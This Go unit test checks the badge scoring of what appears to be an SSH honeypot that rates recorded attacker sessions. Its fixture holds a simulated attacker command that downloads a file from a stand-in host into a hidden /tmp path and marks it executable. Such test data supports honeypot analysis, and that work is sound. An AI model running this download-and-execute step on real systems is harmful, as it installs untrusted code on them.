package badges

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
)

func TestEvaluateSolarisWrongArchAndChmod404(t *testing.T) {
	now := time.Now().UTC()
	b := &ingest.SessionBundle{
		Env:       "solaris11",
		Hostname:  "sparky-t4",
		OS:        "Oracle Solaris 11.2",
		Arch:      "sparc64",
		Password:  "123456",
		StartTime: now,
		EndTime:   now.Add(10 * time.Second),
		Events: []ingest.Event{
			{
				Kind:     "cmd",
				Input:    "uname -m; lscpu; apt-get update; wget http://bad.invalid/x -O /tmp/.x; chmod +x /tmp/.x",
				Output:   "sun4v\n-bash: lscpu: command not found\n-bash: apt-get: command not found\nHTTP request sent, awaiting response... 404 Not Found\n",
				ExitCode: 127,
			},
		},
	}

	got := Evaluate(b, 1)
	for _, want := range []string{"WRONG-ARCH", "BLIND-SCRIPTER", "CHMOD-A-404", "CRYPTO-BRO", "PASSWORD-CRIME"} {
		if !slices.Contains(got.Badges, want) {
			t.Errorf("expected badge %q in %v", want, got.Badges)
		}
	}
	for _, wantMissing := range []string{"lscpu", "apt-get"} {
		if !slices.Contains(got.MissingCommands, wantMissing) {
			t.Errorf("expected missing command %q in %v", wantMissing, got.MissingCommands)
		}
	}
	if got.ComedyScore < 30 {
		t.Errorf("expected high comedy score, got %d", got.ComedyScore)
	}
	fallbackText := strings.ToLower(got.FallbackName + " " + got.FallbackLatin + " " + got.FallbackRoast + " " + got.FallbackDignity)
	for _, forbidden := range []string{"solaris", "sparky-t4", "sparc"} {
		if strings.Contains(fallbackText, forbidden) {
			t.Errorf("fallback species text leaked victim token %q: %q", forbidden, fallbackText)
		}
	}
}
